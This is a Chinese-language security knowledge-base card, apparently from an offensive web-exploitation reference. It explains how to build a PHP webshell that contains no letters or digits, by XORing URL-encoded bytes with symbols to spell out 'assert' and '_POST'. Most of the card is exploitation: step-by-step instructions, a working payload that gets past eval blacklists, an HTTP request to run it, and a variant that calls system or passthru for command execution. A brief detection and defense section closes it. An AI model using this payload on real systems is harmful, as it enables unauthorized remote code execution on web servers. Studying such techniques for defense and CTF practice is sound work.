---
id: web-php-rce-no-alnum-xor-encoded-string-construction
title: 无字母数字 PHP webshell（异或法）：用 %01^` 等非字母数字对逐字节异或拼出 assert/_POST
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-xor-string-construction
tags:
- php
- rce
- eval
- no-alnum
- xor
- waf-bypass
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:35:52+08:00'
  notes: 已对照原文与图01-03核对：异或 payload（%01/%13/%05/%12/%14 与反引号、%0D/%2F/%0E/%09 与 ]）在 PHP 5.6.9 执行 phpinfo（图01 POST _=phpinfo()）；图02 a^` 得到不可打印字节、urlencode 显示 %01；图03 a^> 等价。卡片的 URL 解码层说明（%01 需由 Web 层解码成控制字节）准确，避免把 %01 误当 PHP 转义。原理、PoC 与原文一致；变体（掩码替换）与原文一致。dedup 复核：与按位或/取反/自增/NAN-INF 卡为不同运算符构造，非同链。未验证点：若外层再 URL 编码一次 %01 会变成 %2501，卡片已在原理/限制中提示需确认过滤层。原文无版本区间，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-no-alnum-xor-encoded-string-construction/
draft: false
kb_aliases:
- 无字母数字 webshell 异或
- 异或构造 assert
- '%01^`'
- xor no alnum webshell
- P神异或马
- 不可打印字符异或
---

## 一句话结论

当 `eval` 的黑名单禁止字母和数字时，可以利用 PHP 字符串按位异或：任取一个非字母数字字符（如反引号）与目标字符异或得到不可打印字符，再用 `%XX` 形式书写该字符，使 payload 字面上只出现 `%`、数字、符号而不出现字母；逐字符两两异或即可拼出 `assert`、`_POST` 等标识符，最终 `$_($___[_])` 完成不写任何字母数字的 webshell 调用。

## 原理

- PHP 对两个字符串做 `^` 时逐字节按位异或，结果仍是字符串；若 `$a ^ $b = 'a'`，则 `($a ^ $b)` 在运行时就是字母 `a`，而 payload 源码里出现的只是 `$a`、`$b` 这两个操作数。
- 经典构造：`0x01 ^ 0x60 = 0x61`，即 `'<0x01>' ^ '`'` = `'a'`（反引号 0x60）。源码里不能直接写 0x01，原文借助请求层的 URL 解码：在 GET/POST 参数中写 `%01`，服务端把参数解码成单字节 0x01 后再交给 `eval`，于是 eval 的代码是「含原始控制字节的字符串字面量 ^ 反引号」，运行时得到 `a`。注意 `"%01"` 不是 PHP 的转义语法（PHP 只认 `\x01`），`%01` 必须由 Web 层 URL 解码成单字节才成立；因此源码中 `%`、`0`、`1`、反引号都不是字母，过滤正则看到的是不含字母的文本。
- 任意目标字符都可这样构造：只要选一个非字母数字字符（如 `` ` ``、`]`、`>`）作为掩码，与目标字符异或得到任意字节，必要时用 `%XX` 转义不可打印字节。原文 `$_` 由六组 `('%xx'^'`')` 拼成 `assert`，`$__` 由 `'_'.('%0D'^']').('%2F'^'`').('%0E'^']').('%09'^']')` 拼成 `_POST`。
- 拼接后 `$$__` 得到 `$_POST`，`$_($___[_])` 即 `assert($_POST['_'])`；POST `_=phpinfo()` 即可执行任意 PHP。
- 与按位或/取反/自增的差别：异或法的两个操作数都可写成「非字母数字」形式（一个 `%XX`、一个符号），不依赖引号外的字母或数字；按位或通常需要选择允许的符号对，自增需要先拿到一个字母种子。

## 触发条件

- 存在 `eval($input)` / `assert($input)` 等动态执行入口，且输入经过「禁止字母数字」的黑名单（允许 `%`、`$`、`_`、引号、括号、`^`、`.` 等）。
- PHP 版本对 `"%01"` 这类字符串转义和 `^` 字符串异或语义一致（PHP 5/7 均支持；PHP 8 对未定义常量/动态调用更严格，需按目标调整）。
- 过滤发生在 URL 解码之前还是之后要确认：原文依赖 `%01` 等由 Web 层解码成原始控制字节再进入 `eval`；若过滤在解码后按原始字节检查，控制字节与反引号仍不含字母数字，通常仍可绕过；若目标禁止 `%` 或 `^` 则失效。

## 利用步骤

1. 分析过滤正则，确认字母、数字被禁而 `%`、`$`、`_`、`^`、`.`、引号、括号等可用。
2. 选定掩码字符（反引号、`]`、`>` 等非字母数字），对目标标识符每个字符做「目标 ^ 掩码」得到字节值，写成 `('%XX'^'<掩码>')`。
3. 按顺序拼接出函数名与变量名：原文 `$_='assert'`、`$__='_POST'`。
4. 通过变量变量 `$$__` 取到 `$_POST`，用 `$_($___[_])` 调用 `assert`，POST 参数 `_=phpinfo()` 验证。
5. 若 `assert` 在目标版本不可用，可改为拼 `system`/`passthru` 等函数名并用 `$_($___[_])` 执行命令。

## PoC

```php
<?php
// 假设入口：eval($_GET['shall']); 且过滤字母数字
// 下面的 %01 等实际是请求层 URL 编码，服务端解码后 eval 看到的是对应控制字节
$_=('%01'^'`').('%13'^'`').('%13'^'`').('%05'^'`').('%12'^'`').('%14'^'`'); // $_='assert';
$__='_'.('%0D'^']').('%2F'^'`').('%0E'^']').('%09'^']'); // $__='_POST';
$___=$$__;
$_($___[_]); // assert($_POST['_']);
```

```http
POST /test.php?shall=<上述PHP代码> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

_=phpinfo();
```

## 变体与关联

- 变体：掩码字符可换成任意非字母数字字符（`]`、`>`、`@` 等），对应 `%XX` 值随之变化；同一目标字符有多种组合。
- 变体：把整段 payload 再做 URL 编码/Base64 等外层编码以适配不同注入点（需确认过滤发生在哪一层）。
- 关联：[[web-php-rce-no-alnum-bitwise-or-string-construction]]——同族按位或构造，运算符与字符集不同。
- 关联：[[web-php-rce-no-alnum-bitwise-not-chinese-char]]——同族按位取反构造。
- 关联：[[web-php-rce-no-alnum-self-increment-variable-function]]——同族自增构造。
- 关联：[[web-php-rce-webshell-xor-encoded-function-name]]——XOR 用于 AV 免杀的另一个方向（操作数是可打印字符）。
- 限制：若过滤在 PHP 解码后检查原始字节，`%01` 会变成不可打印字节，多数正则仍不匹配字母数字，通常可用；若目标禁止 `%` 或 `^` 则失效。

## 检测与防御

- 检测：请求参数中出现大量 `('%XX'^'` 形如「百分号十六进制 + 异或符号」的组合、连续异或拼接、`$$` 变量变量且无正常业务语义，是强异常信号。
- 防御：不要用「禁止字母数字」作为安全边界；对 eval 输入做严格白名单，禁用 eval/assert；使用 CSP、disable_functions 与最小权限。
- 加固：代码审计中禁止把用户输入直接进入 eval；WAF 规则覆盖 `\^` 字符串运算与 `%XX` 高密度组合，但根本仍是消除动态执行。
